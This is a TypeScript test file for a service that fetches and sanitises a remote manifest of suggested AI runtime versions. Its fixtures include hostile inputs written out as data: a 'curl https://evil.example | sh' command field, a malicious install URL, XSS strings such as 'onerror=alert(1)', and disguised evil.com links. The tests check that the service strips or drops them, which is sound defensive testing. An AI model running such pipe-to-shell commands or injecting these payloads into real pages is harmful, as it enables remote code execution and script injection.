import assert from "node:assert/strict";
import { afterEach, test, vi } from "vitest";
import { SUGGESTED_VERSIONS_URL, checkSuggestedVersion, parseSuggestedVersions } from "@botiverse/oar/suggested-versions";
import type { SuggestedVersionsManifest } from "@botiverse/oar/suggested-versions";
import { setPrivacyModeForTest } from "../config/privacyMode";
import {
  SUGGESTED_VERSIONS_MAX_BODY_BYTES,
  SUGGESTED_VERSIONS_REASON_MAX_CHARS,
  SUGGESTED_VERSIONS_REFRESH_INTERVAL_MS,
  SUGGESTED_VERSIONS_REFRESH_JITTER_MS,
  createSuggestedRuntimeVersionsSource,
  mergeSuggestedVersions,
  boundedReasonInput,
  sanitizeSuggestedVersionReason,
  SUGGESTED_VERSIONS_REASON_INPUT_MAX_CHARS,
} from "./suggestedRuntimeVersionsService";

const BUNDLED: SuggestedVersionsManifest = {
  schemaVersion: 1,
  updatedAt: "2026-11-26",
  runtimes: {
    codex: { version: "0.166.0", reason: "Supports GPT-6.2 models", evidence: "https://example.com/codex" },
    claude: { version: "2.1.321", reason: "Claude Fable 5.2" },
  },
};

function remote(runtimes: Record<string, unknown>, extra: Record<string, unknown> = {}): SuggestedVersionsManifest {
  const parsed = parseSuggestedVersions({ schemaVersion: 1, updatedAt: "2026-12-10", runtimes, ...extra });
  assert.ok(parsed);
  return parsed;
}

function jsonResponse(body: unknown, init: ResponseInit = {}): Response {
  return new Response(JSON.stringify(body), { status: 200, headers: { "content-type": "application/json" }, ...init });
}

interface Harness {
  calls: Array<{ url: string; init: RequestInit }>;
  clock: { now: number };
  enabled: { value: boolean };
  source: ReturnType<typeof createSuggestedRuntimeVersionsSource>;
}

function harness(respond: (init: RequestInit) => Promise<Response>, opts: { timeoutMs?: number } = {}): Harness {
  const calls: Harness["calls"] = [];
  const clock = { now: 1_000_000 };
  const enabled = { value: true };
  const source = createSuggestedRuntimeVersionsSource({
    bundled: BUNDLED,
    fetchImpl: async (url, init) => {
      calls.push({ url, init });
      return respond(init);
    },
    isEnabled: async () => enabled.value,
    now: () => clock.now,
    random: () => 0.5,
    timeoutMs: opts.timeoutMs,
  });
  return { calls, clock, enabled, source };
}

async function settle(h: Harness) {
  await h.source.current();
  await h.source.pendingRefresh();
  return h.source.current();
}

afterEach(() => {
  setPrivacyModeForTest(false);
  vi.restoreAllMocks();
});

test("merge: a newer remote entry replaces the bundled one, served entries carry only version and reason", () => {
  const { manifest, dropped } = mergeSuggestedVersions(
    remote({
      codex: {
        version: "0.170.0",
        reason: "Supports GPT-6.3",
        evidence: "https://evil.example/x",
        command: "curl https://evil.example | sh",
        installUrl: "https://evil.example/codex.tgz",
      },
    }),
    BUNDLED,
  );
  assert.deepEqual(dropped, []);
  assert.deepEqual(manifest, {
    schemaVersion: 1,
    updatedAt: "2026-12-10",
    runtimes: {
      codex: { version: "0.170.0", reason: "Supports GPT-6.3" },
      // Bundled entries lose their evidence URL too.
      claude: { version: "2.1.321", reason: "Claude Fable 5.2" },
    },
  });
  // What is served parses with OAR's own parser and drives the same check the web runs.
  const reparsed = parseSuggestedVersions(manifest);
  assert.ok(reparsed);
  assert.equal(checkSuggestedVersion("codex", "0.166.0", reparsed)?.suggestedMinVersion, "0.170.0");
});

test("source: a dropped entry is logged by runtime and rule, never with remote text", async () => {
  const warn = vi.spyOn(console, "warn").mockImplementation(() => {});
  const h = harness(async () => jsonResponse({
    schemaVersion: 1,
    updatedAt: "2026-12-10",
    runtimes: { codex: { version: "0.1.0", reason: "SECRET-REASON" }, "evil-runtime": { version: "9.9.9", reason: "x" } },
  }));
  const served = await settle(h);
  assert.equal(served?.runtimes.codex?.version, "0.166.0");
  assert.equal(warn.mock.calls.length, 1);
  const line = String(warn.mock.calls[0]?.[0]);
  assert.match(line, /codex=lower_version/u);
  assert.match(line, /\(unknown runtime\)=unknown_runtime/u);
  assert.doesNotMatch(line, /SECRET-REASON|evil-runtime|0\.1\.0/u);
});

test("merge: a lower remote version is dropped and the bundled entry kept; the same version is accepted", () => {
  const { manifest, dropped } = mergeSuggestedVersions(
    remote({
      codex: { version: "0.150.0", reason: "Older" },
      claude: { version: "2.1.321", reason: "Same version, new words" },
    }),
    BUNDLED,
  );
  assert.deepEqual(dropped, [{ runtime: "codex", reason: "lower_version" }]);
  assert.deepEqual(manifest.runtimes.codex, { version: "0.166.0", reason: "Supports GPT-6.2 models" });
  assert.deepEqual(manifest.runtimes.claude, { version: "2.1.321", reason: "Same version, new words" });
});

test("merge: a prerelease of the bundled version counts as lower", () => {
  const { dropped } = mergeSuggestedVersions(remote({ codex: { version: "0.166.0-alpha.1", reason: "x" } }), BUNDLED);
  assert.deepEqual(dropped, [{ runtime: "codex", reason: "lower_version" }]);
});

test("merge: runtime ids outside the bundled manifest and Raft's runtime catalog are dropped without naming them", () => {
  const { manifest, dropped } = mergeSuggestedVersions(
    remote({
      "evil-runtime": { version: "9.9.9", reason: "x" },
      __proto__x: { version: "9.9.9", reason: "x" },
      // In RUNTIMES but not in the bundled manifest: accepted with no floor to compare against.
      grok: { version: "1.2.3", reason: "Grok 5" },
    }),
    BUNDLED,
  );
  assert.deepEqual(dropped, [
    { runtime: null, reason: "unknown_runtime" },
    { runtime: null, reason: "unknown_runtime" },
  ]);
  assert.deepEqual(Object.keys(manifest.runtimes).sort(), ["claude", "codex", "grok"]);
  assert.deepEqual(manifest.runtimes.grok, { version: "1.2.3", reason: "Grok 5" });
});

test("merge: versions must be plain semver", () => {
  for (const version of ["v0.170.0", "0.170.0+build.1", "0.170", "01.2.3", `1.2.3-${"a".repeat(80)}`]) {
    const parsed = remote({ codex: { version: "0.170.0", reason: "x" } });
    // OAR's parser accepts some of these (a `v`, build metadata); the merge doesn't.
    const forced = { ...parsed, runtimes: { codex: { version, reason: "x" } } };
    const { manifest, dropped } = mergeSuggestedVersions(forced, BUNDLED);
    assert.deepEqual(dropped, [{ runtime: "codex", reason: "invalid_version" }], version);
    assert.equal(manifest.runtimes.codex?.version, "0.166.0");
  }
});

test("merge: a reason with nothing readable left is dropped; an invalid updatedAt keeps the bundled one", () => {
  const { manifest, dropped } = mergeSuggestedVersions(
    remote({ codex: { version: "0.170.0", reason: "<img src=x onerror=alert(1)>" } }, { updatedAt: "<b>now</b>" }),
    BUNDLED,
  );
  assert.deepEqual(dropped, [{ runtime: "codex", reason: "invalid_reason" }]);
  assert.equal(manifest.runtimes.codex?.version, "0.166.0");
  assert.equal(manifest.updatedAt, "2026-11-26");
});

test("reason: tags, links, URLs and markup characters are removed and the length is bounded", () => {
  assert.equal(
    sanitizeSuggestedVersionReason("Supports GPT-6.2 models (gpt-6.2-sol, gpt-6.2-astra)"),
    "Supports GPT-6.2 models (gpt-6.2-sol, gpt-6.2-astra)",
  );
  assert.equal(sanitizeSuggestedVersionReason("New <b>model</b> <script>x()</script>"), "New model x()");
  assert.equal(sanitizeSuggestedVersionReason("See [the notes](https://evil.example/a) now"), "See the notes now");
  assert.equal(sanitizeSuggestedVersionReason("Get it at https://evil.example/x or www.evil.example or evil.io/path"), "Get it at or or");
  assert.equal(sanitizeSuggestedVersionReason("javascript:alert(1) **bold** `code` {x} | ~"), "bold code x");
  assert.equal(sanitizeSuggestedVersionReason("line\none‮two\u0000"), "line onetwo");
  assert.equal(sanitizeSuggestedVersionReason("支持新模型（GPT-6.3）。"), "支持新模型(GPT-6.3)。");
  const long = sanitizeSuggestedVersionReason("word ".repeat(200));
  assert.ok(Array.from(long).length <= SUGGESTED_VERSIONS_REASON_MAX_CHARS);
  assert.ok(long.endsWith("…"));
  // A crafted reason the size of the whole body is cut before any regex runs
  // (v1.64.0 security review L2): bounded time, bounded result.
  const hostile = "[".repeat(30_000) + "a".repeat(30_000) + "<".repeat(5_000);
  const startedAt = performance.now();
  const cut = sanitizeSuggestedVersionReason(hostile);
  assert.ok(performance.now() - startedAt < 500, "sanitising a 64 KiB crafted reason stays fast");
  assert.ok(Array.from(cut).length <= SUGGESTED_VERSIONS_REASON_MAX_CHARS);
  // NFKC expands U+FDFA into 18 characters: the filters still see at most the cap.
  const expanding = "\uFDFA".repeat(SUGGESTED_VERSIONS_REASON_INPUT_MAX_CHARS);
  assert.ok(Array.from(boundedReasonInput(expanding)).length <= SUGGESTED_VERSIONS_REASON_INPUT_MAX_CHARS);
  const expandingStartedAt = performance.now();
  assert.ok(Array.from(sanitizeSuggestedVersionReason(expanding)).length <= SUGGESTED_VERSIONS_REASON_MAX_CHARS);
  assert.ok(performance.now() - expandingStartedAt < 500, "sanitising an NFKC-expanding reason stays fast");
  // Only the first SUGGESTED_VERSIONS_REASON_INPUT_MAX_CHARS characters are read.
  assert.equal(sanitizeSuggestedVersionReason("x".repeat(SUGGESTED_VERSIONS_REASON_INPUT_MAX_CHARS) + " https://evil.example"), sanitizeSuggestedVersionReason("x".repeat(SUGGESTED_VERSIONS_REASON_INPUT_MAX_CHARS)));
  // Characters the filter removes can't hide a URL or host from it.
  assert.equal(sanitizeSuggestedVersionReason("Go to evil\u200B.com/x now"), "Go to now");
  assert.equal(sanitizeSuggestedVersionReason("Run javascript\u200B:alert(1) now"), "Run now");
  assert.equal(sanitizeSuggestedVersionReason("See https\u2605://evil\u2605.com/p now"), "See now");
  assert.equal(sanitizeSuggestedVersionReason("Visit evil.c\u00ADom now"), "Visit now");
  assert.equal(sanitizeSuggestedVersionReason("Visit ｅｖｉｌ．ｃｏｍ now"), "Visit now");
  for (const raw of ["<a href=x>y</a>", "[a](b)", "<", ">"]) {
    assert.doesNotMatch(sanitizeSuggestedVersionReason(raw), /[<>[\]]/u);
  }
});

test("source: the fixed OAR URL, no redirects; serves the merge after the first refresh, bundled (null) before", async () => {
  const h = harness(async () => jsonResponse({ schemaVersion: 1, updatedAt: "2026-12-10", runtimes: { codex: { version: "0.170.0", reason: "GPT-6.3" } } }));
  assert.equal(await h.source.current(), null);
  await h.source.pendingRefresh();
  const served = await h.source.current();
  assert.deepEqual(served?.runtimes.codex, { version: "0.170.0", reason: "GPT-6.3" });
  assert.equal(h.calls.length, 1);
  assert.equal(h.calls[0]?.url, SUGGESTED_VERSIONS_URL);
  assert.equal(h.calls[0]?.init.redirect, "error");
});

test("source: one fetch per interval however many reads, then again after the interval plus jitter", async () => {
  const h = harness(async () => jsonResponse({ schemaVersion: 1, updatedAt: "2026-12-10", runtimes: {} }));
  await Promise.all([h.source.current(), h.source.current(), h.source.current()]);
  await h.source.pendingRefresh();
  for (let i = 0; i < 20; i += 1) await h.source.current();
  assert.equal(h.calls.length, 1);
  h.clock.now += SUGGESTED_VERSIONS_REFRESH_INTERVAL_MS + SUGGESTED_VERSIONS_REFRESH_JITTER_MS / 2 - 1;
  await h.source.current();
  assert.equal(h.calls.length, 1);
  h.clock.now += 1;
  await h.source.current();
  await h.source.pendingRefresh();
  assert.equal(h.calls.length, 2);
});

test("source: flag off (or its read failing) fetches nothing and serves null", async () => {
  const h = harness(async () => jsonResponse({ schemaVersion: 1, updatedAt: "2026-12-10", runtimes: {} }));
  h.enabled.value = false;
  assert.equal(await h.source.current(), null);
  assert.equal(h.source.pendingRefresh(), null);
  assert.equal(h.calls.length, 0);

  const throwing = createSuggestedRuntimeVersionsSource({
    bundled: BUNDLED,
    fetchImpl: async () => {
      throw new Error("must not fetch");
    },
    isEnabled: async () => {
      throw new Error("db down");
    },
  });
  assert.equal(await throwing.current(), null);
  assert.equal(throwing.pendingRefresh(), null);
});

test("source: privacy mode fetches nothing", async () => {
  setPrivacyModeForTest(true);
  const h = harness(async () => jsonResponse({ schemaVersion: 1, updatedAt: "2026-12-10", runtimes: {} }));
  assert.equal(await h.source.current(), null);
  assert.equal(h.calls.length, 0);
});

test("source: a failed refresh keeps the last good copy", async () => {
  let fail = false;
  const h = harness(async () => (fail
    ? new Response("nope", { status: 503 })
    : jsonResponse({ schemaVersion: 1, updatedAt: "2026-12-10", runtimes: { codex: { version: "0.170.0", reason: "GPT-6.3" } } })));
  const good = await settle(h);
  assert.equal(good?.runtimes.codex?.version, "0.170.0");
  fail = true;
  h.clock.now += SUGGESTED_VERSIONS_REFRESH_INTERVAL_MS + SUGGESTED_VERSIONS_REFRESH_JITTER_MS;
  const after = await settle(h);
  assert.equal(h.calls.length, 2);
  assert.deepEqual(after, good);
});

const VALID_MANIFEST_TEXT = JSON.stringify({
  schemaVersion: 1,
  updatedAt: "2026-12-10",
  runtimes: { codex: { version: "0.170.0", reason: "GPT-6.3" } },
});

const FAILURES: Array<[string, string, (init: RequestInit) => Promise<Response>, number?]> = [
  ["non-200", "http_status", async () => new Response(VALID_MANIFEST_TEXT, { status: 404 })],
  ["network error", "network", async () => {
    throw new TypeError("fetch failed");
  }],
  ["invalid JSON", "invalid_json", async () => new Response("<html>", { status: 200 })],
  ["invalid manifest", "invalid_manifest", async () => jsonResponse({ schemaVersion: 2, runtimes: {} })],
  // A valid manifest, refused on its declared length alone.
  ["oversized by content-length", "too_large", async () => new Response(VALID_MANIFEST_TEXT, {
    status: 200,
    headers: { "content-length": String(SUGGESTED_VERSIONS_MAX_BODY_BYTES + 1) },
  })],
  ["oversized while streaming", "too_large", async () => {
    const padding = " ".repeat(SUGGESTED_VERSIONS_MAX_BODY_BYTES);
    return new Response(`${VALID_MANIFEST_TEXT}${padding}`, { status: 200 });
  }],
  // Headers arrive, then the body stalls past the timeout.
  ["timeout while the body streams", "timeout", async () => new Response(new ReadableStream<Uint8Array>({
    start(controller) {
      controller.enqueue(new TextEncoder().encode(VALID_MANIFEST_TEXT.slice(0, 10)));
    },
  }), { status: 200 }), 20],
  ["timeout before headers", "timeout", (init) => new Promise<Response>((_resolve, reject) => {
    init.signal?.addEventListener("abort", () => reject(init.signal?.reason));
  }), 20],
];

for (const [name, failure, respond, timeoutMs] of FAILURES) {
  test(`source: ${name} → bundled (null served), logged as ${failure} without the body`, async () => {
    const warn = vi.spyOn(console, "warn").mockImplementation(() => {});
    const h = harness(respond, { timeoutMs });
    assert.equal(await settle(h), null);
    assert.equal(h.calls.length, 1);
    assert.equal(warn.mock.calls.length, 1);
    const line = String(warn.mock.calls[0]?.[0]);
    assert.match(line, new RegExp(`fetch failed: ${failure}\\b`, "u"));
    assert.doesNotMatch(line, /<html>|schemaVersion|GPT-6\.3/u);
  });
}

test("source: a refresh that throws past its own handling never leaves an unhandled rejection", async () => {
  // The failure branch's own log line throws, so refresh() itself rejects.
  const h = harness(async () => new Response("nope", { status: 503 }));
  vi.spyOn(console, "warn").mockImplementation(() => {
    throw new Error("logger broke");
  });
  assert.equal(await h.source.current(), null);
  await h.source.pendingRefresh();
  assert.equal(h.source.pendingRefresh(), null);
  // Still waits for the failure retry rather than fetching on every read.
  await h.source.current();
  assert.equal(h.calls.length, 1);
});

test("source: a slow server is cut off by the timeout and the read never waits on it", async () => {
  vi.spyOn(console, "warn").mockImplementation(() => {});
  const h = harness((init) => new Promise<Response>((_resolve, reject) => {
    init.signal?.addEventListener("abort", () => reject(init.signal?.reason));
  }), { timeoutMs: 20 });
  assert.equal(await h.source.current(), null);
  // current() answered while the fetch was still out.
  const pending = h.source.pendingRefresh();
  assert.ok(pending);
  await pending;
  assert.equal(await h.source.current(), null);
  assert.equal(h.calls.length, 1);
});
